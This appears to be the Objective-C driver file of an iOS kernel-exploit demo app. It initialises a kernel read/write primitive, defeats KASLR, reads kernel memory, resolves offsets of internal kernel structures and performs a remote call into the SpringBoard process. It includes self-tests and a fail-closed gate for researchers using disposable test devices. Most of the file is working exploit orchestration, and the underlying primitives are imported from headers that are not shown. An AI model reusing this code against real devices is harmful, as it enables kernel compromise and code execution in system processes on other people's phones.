#import "bridging_header.h"
#import "bulk_session_lease.h"
#import "demo_target.h"
#import "remotecall/duo_milestone.h"
#import "remotecall/duo_worker_io.h"
#import "krw.h"
#import "krw_private.h"
#import "rc_compat.h"
#import "remotecall.h"

#import <mach-o/loader.h>
#import <sys/sysctl.h>

static void DemoLog(NSString *line)
{
    NSLog(@"[Demo] %@", line);
    static NSFileHandle *handle;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSString *path = [NSHomeDirectory()
            stringByAppendingPathComponent:@"Documents/Demo.log"];
        [NSFileManager.defaultManager createFileAtPath:path
                                              contents:nil
                                            attributes:nil];
        handle = [NSFileHandle fileHandleForWritingAtPath:path];
        [handle seekToEndOfFile];
    });

    NSData *data = [[line stringByAppendingString:@"\n"]
        dataUsingEncoding:NSUTF8StringEncoding];
    @try {
        [handle writeData:data];
    } @catch (__unused NSException *exception) {
    }
}

static NSString *RCSysctlString(const char *name)
{
    size_t size = 0;
    if (sysctlbyname(name, NULL, &size, NULL, 0) != 0 || size == 0) return nil;
    char *buf = calloc(1, size + 1);
    if (!buf) return nil;
    if (sysctlbyname(name, buf, &size, NULL, 0) != 0) {
        free(buf);
        return nil;
    }
    NSString *result = [NSString stringWithUTF8String:buf];
    free(buf);
    return result;
}

static NSString *RCDeviceDescriptor(void)
{
    NSString *model = RCSysctlString("hw.model") ?: @"unknown";
    NSString *version = RCSysctlString("kern.osproductversion") ?: @"unknown";
    NSString *build = RCSysctlString("kern.osversion") ?: @"unknown";
    return [NSString stringWithFormat:@"%@ iOS %@ (%@)", model, version, build];
}

// The legacy (39-bit) RemoteCall path depends on H12-specific exact/max ANE
// write-graph semantics and on the H12 thread_set_exception_ports stack layout.
// Newer 39-bit SoCs (for example A17 Pro, ANE subtype 7) share the kernel VA
// width but not those write semantics. Running the legacy overlay there can
// corrupt kernel state and trigger a kernel data abort (far=0) asynchronously
// in an unrelated process.
//
// Fail closed by default; an explicit opt-in marker inside the app's own
// Documents directory enables it for researchers on disposable test devices.
static BOOL RCLegacyOverlayAllowed(NSString **reason)
{
    NSString *path = [NSHomeDirectory() stringByAppendingPathComponent:
        @"Documents/EnableLegacyRemoteCall"];
    if ([[NSFileManager defaultManager] fileExistsAtPath:path]) return YES;
    if (reason) *reason =
        @"legacy 39-bit RemoteCall is gated off on this device: the "
        @"H12-specific exact/max ANE write graphs and exception-port install "
        @"chain are not verified for this SoC. Use RCLegacyProbeRun or "
        @"KRWSelfTestRun instead. To opt in on a disposable test device, "
        @"create Documents/EnableLegacyRemoteCall and reboot first.";
    return NO;
}

static void ReportRemoteCallStage(void (^report)(DemoPhase), NSInteger stage)
{
    switch (stage) {
        case 0: report(DemoPhaseFind); break;
        case 1: report(DemoPhaseRemoteCall); break;
        case 2: report(DemoPhaseRemoteCall2); break;
        case 3: report(DemoPhaseRemoteCall3); break;
        default: break;
    }
}

static BOOL RunDuoOperation(BOOL runOverlay,
                            void (^report)(DemoPhase),
                            pid_t *remotePID)
{
    RCDuoWorkerIOPrepareLocalToken();
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        RCDuoWorkerIOServer();
    });

    RCDuoWorkerIO io = {.fd = -1};
    NSError *error = nil;
    BOOL connected = RCDuoWorkerIOConnect(&io, NULL, &error);
    BOOL attached = connected && krw_duo_attach_worker_io(&io, &error);
    BOOL passed = NO;
    if (attached && runOverlay) {
        passed = krw_duo_remote_call(^(NSInteger stage) {
            if (report) ReportRemoteCallStage(report, stage);
        }, ^(NSString *line) {
            DemoLog(line);
        }, &error);
    } else if (attached) {
        passed = krw_duo_getpid(remotePID, ^(NSString *line) {
            DemoLog(line);
        }, &error);
    }

    if (attached) krw_duo_detach_worker_io();
    if (io.fd >= 0 && !krw_duo_worker_io_quarantined()) {
        RCDuoWorkerIOQuiesce(&io, NULL);
        RCDuoWorkerIOClose(&io);
    }
    if (!passed) {
        DemoLog([NSString stringWithFormat:@"Duo %@ failed: %@",
            runOverlay ? @"RemoteCall" : @"getpid",
            error.localizedDescription ?: @"unknown error"]);
    }
    return passed;
}

static BOOL RunDuo(void (^report)(DemoPhase))
{
    return RunDuoOperation(YES, report, NULL);
}

static BOOL RunLegacy(void (^report)(DemoPhase))
{
    if (!rc_compat_init()) {
        DemoLog(@"legacy compatibility layout is unavailable");
        return NO;
    }

    NSString *error = nil;
    if (!RCBulkSessionBegin(&error)) {
        DemoLog([NSString stringWithFormat:
            @"bulk session begin failed; reboot before retrying: %@", error]);
        return NO;
    }

    int status = rc_run(^(NSInteger stage) {
        ReportRemoteCallStage(report, stage);
    });

    NSString *endError = nil;
    if (!RCBulkSessionEnd(&endError)) {
        DemoLog([NSString stringWithFormat:
            @"bulk session end failed; reboot before retrying: %@", endError]);
        return NO;
    }
    if (status != 0) {
        DemoLog([NSString stringWithFormat:@"RemoteCall failed: %d", status]);
        return NO;
    }
    return YES;
}

void KRWSelfTestRun(void (^completion)(BOOL))
{
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        BOOL passed = NO;
        KRWInfo info = {0};
        NSString *layoutError = nil;
        uint32_t magic = 0;
        const RCDemoLayout *layout = NULL;
        int status = krw_init(^(NSString *line) {
            DemoLog(line);
        });
        if (status != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:
                @"KRW SELFTEST init failed: %@", krw_last_error()]);
            goto cleanup;
        }

        info = krw_info();
        if (!krw_uses_socket_carrier()) {
            DemoLog(@"KRW SELFTEST socket carrier is not active");
            goto cleanup;
        }
        if (krw_kreadbuf(info.kernelBase, &magic, sizeof(magic)) !=
                KRWStatusOK || magic != MH_MAGIC_64) {
            DemoLog([NSString stringWithFormat:
                @"KRW SELFTEST kernel header read failed: magic=%#x error=%@",
                magic, krw_last_error()]);
            goto cleanup;
        }
        if (!RCDemoResolveTarget(&layoutError) ||
            !(layout = RCDemoCurrentLayout())) {
            DemoLog([NSString stringWithFormat:
                @"KRW SELFTEST layout failed: %@",
                layoutError ?: @"unknown error"]);
            goto cleanup;
        }
        DemoLog([NSString stringWithFormat:
            @"KRW SELFTEST PASS va=%u tro=%#x ast=%#x ctid=%#x guard=%#x action=%#x carrier=socket",
            layout->kernel_va_bits, layout->thread_t_tro,
            layout->thread_ast, layout->thread_ctid,
            layout->task_exc_guard, layout->exception_action_size]);
        passed = YES;

cleanup:;
        int cleanupStatus = krw_deinit();
        if (cleanupStatus != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:
                @"KRW SELFTEST cleanup failed: %@", krw_last_error()]);
            passed = NO;
        }
        finish(passed);
    });
}

void RCGetPIDSelfTestRun(void (^completion)(BOOL))
{
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        BOOL passed = NO;
        NSString *layoutError = nil;
        pid_t remotePID = -1;
        int status = krw_init(^(NSString *line) {
            DemoLog(line);
        });
        if (status != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:
                @"RC GETPID init failed: %@", krw_last_error()]);
            goto cleanup;
        }

        if (!RCDemoResolveTarget(&layoutError) ||
            RCDemoCurrentTarget() != RCDemoTargetDuo) {
            DemoLog([NSString stringWithFormat:
                @"RC GETPID layout failed: %@",
                layoutError ?: @"42-bit Duo layout is unavailable"]);
            goto cleanup;
        }

        passed = RunDuoOperation(NO, nil, &remotePID);
        if (passed) {
            DemoLog([NSString stringWithFormat:
                @"RC GETPID SELFTEST PASS pid=%d carrier=socket", remotePID]);
        }

cleanup:;
        if (krw_duo_worker_io_quarantined()) {
            DemoLog(@"RC GETPID cleanup quarantined the worker; app retained and reboot required");
            return;
        }
        int cleanupStatus = krw_deinit();
        if (cleanupStatus != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:
                @"RC GETPID cleanup failed: %@", krw_last_error()]);
            passed = NO;
        }
        finish(passed);
    });
}

void RCLegacyProbeRun(void (^completion)(BOOL))
{
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        BOOL passed = NO;
        NSString *layoutError = nil;
        NSString *probeReport = nil;
        DemoLog([NSString stringWithFormat:
            @"LEGACY PROBE device=%@", RCDeviceDescriptor()]);
        int status = krw_init(^(NSString *line) {
            DemoLog(line);
        });
        if (status != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:
                @"LEGACY PROBE init failed: %@", krw_last_error()]);
            goto cleanup;
        }
        if (!RCDemoResolveTarget(&layoutError)) {
            DemoLog([NSString stringWithFormat:
                @"LEGACY PROBE layout failed: %@",
                layoutError ?: @"unknown error"]);
            goto cleanup;
        }
        const RCDemoLayout *layout = RCDemoCurrentLayout();
        DemoLog([NSString stringWithFormat:
            @"LEGACY PROBE layout va=%u tro=%#x ast=%#x ctid=%#x "
             "guard=%#x action=%#x carrier=socket",
            layout->kernel_va_bits, layout->thread_t_tro,
            layout->thread_ast, layout->thread_ctid,
            layout->task_exc_guard, layout->exception_action_size]);
        passed = RCLegacyProbe(&probeReport);
        if (probeReport) {
            DemoLog([NSString stringWithFormat:
                @"LEGACY PROBE summary %@", probeReport]);
        }

cleanup:;
        int cleanupStatus = krw_deinit();
        if (cleanupStatus != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:
                @"LEGACY PROBE cleanup failed: %@", krw_last_error()]);
            passed = NO;
        }
        DemoLog(passed ? @"LEGACY PROBE PASS" : @"LEGACY PROBE FAIL");
        finish(passed);
    });
}

void RemoteCallRun(void (^phase)(DemoPhase))
{
    void (^report)(DemoPhase) = [phase copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        report(DemoPhaseKASLR);
        DemoLog([NSString stringWithFormat:@"RemoteCall device=%@",
            RCDeviceDescriptor()]);
        int status = krw_init(^(NSString *line) {
            DemoLog(line);
            if ([line containsString:@"KASLR RESOLVED"] ||
                [line containsString:@"KASLR CACHE HIT"]) {
                report(DemoPhaseExploit);
            }
        });
        if (status != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:@"krw_init failed: %@",
                krw_last_error()]);
            int cleanup = krw_deinit();
            if (cleanup != KRWStatusOK) {
                DemoLog([NSString stringWithFormat:
                    @"KRW cleanup after initialization failure failed: %@",
                    krw_last_error()]);
            }
            report(DemoPhaseFailed);
            return;
        }

        KRWInfo info = krw_info();
        DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx",
            info.kernelSlide, info.kernelBase]);

        NSString *layoutError = nil;
        if (!RCDemoResolveTarget(&layoutError)) {
            DemoLog([NSString stringWithFormat:
                @"RemoteCall layout resolution failed: %@",
                layoutError ?: @"unknown error"]);
            krw_deinit();
            report(DemoPhaseFailed);
            return;
        }

        RCDemoTarget target = RCDemoCurrentTarget();
        BOOL duoRemoteCall = target == RCDemoTargetDuo;
        const RCDemoLayout *layout = RCDemoCurrentLayout();
        DemoLog([NSString stringWithFormat:
            @"RemoteCall layout=%@ va=%u proc_ro=%#x task=%#x threads=%#x "
             "tro=%#x ast=%#x ctid=%#x guard=%#x ipc=%#x/%#x/%#x name=%#x(%u)",
            duoRemoteCall ? @"duo" : @"legacy", layout->kernel_va_bits,
            layout->proc_ro, layout->proc_ro_task, layout->task_threads,
            layout->thread_t_tro, layout->thread_ast, layout->thread_ctid,
            layout->task_exc_guard, layout->task_itk_space,
            layout->ipc_space_table,
            layout->ipc_port_kobject, layout->proc_name[0],
            layout->proc_name_count]);

        pid_t springBoardPID = RCDemoPIDForName("SpringBoard");
        if (springBoardPID <= 1) {
            DemoLog(@"SpringBoard process lookup failed");
            krw_deinit();
            report(DemoPhaseFailed);
            return;
        }
        DemoLog([NSString stringWithFormat:@"SpringBoard pid=%d",
            springBoardPID]);

        if (!duoRemoteCall) {
            NSString *gateReason = nil;
            if (!RCLegacyOverlayAllowed(&gateReason)) {
                DemoLog([NSString stringWithFormat:
                    @"Legacy RemoteCall blocked: %@",
                    gateReason ?: @"unverified legacy target"]);
                krw_deinit();
                report(DemoPhaseFailed);
                return;
            }
        }

        if (!duoRemoteCall && !RCBulkSessionAdmit(&layoutError)) {
            DemoLog(layoutError ?: @"bulk session admission failed");
            krw_deinit();
            report(DemoPhaseFailed);
            return;
        }

        BOOL passed = duoRemoteCall ? RunDuo(report) : RunLegacy(report);
        // Demo suspends and exits after Done. Restore the socket's six kernel
        // queue words before that exit; closing the live socket cannot do it.
        if (duoRemoteCall && krw_duo_worker_io_quarantined()) {
            DemoLog(
                @"KRW cleanup skipped because RemoteCall retained an unsafe worker");
            passed = NO;
        } else if (!duoRemoteCall && rc_session_unsafe()) {
            DemoLog(
                @"KRW cleanup skipped because RemoteCall retained an unsafe mutex; reboot required");
            passed = NO;
        } else {
            int cleanup = krw_deinit();
            if (cleanup != KRWStatusOK) {
                DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@",
                    krw_last_error()]);
                passed = NO;
            }
        }
        report(passed ? DemoPhaseDone : DemoPhaseFailed);
    });
}
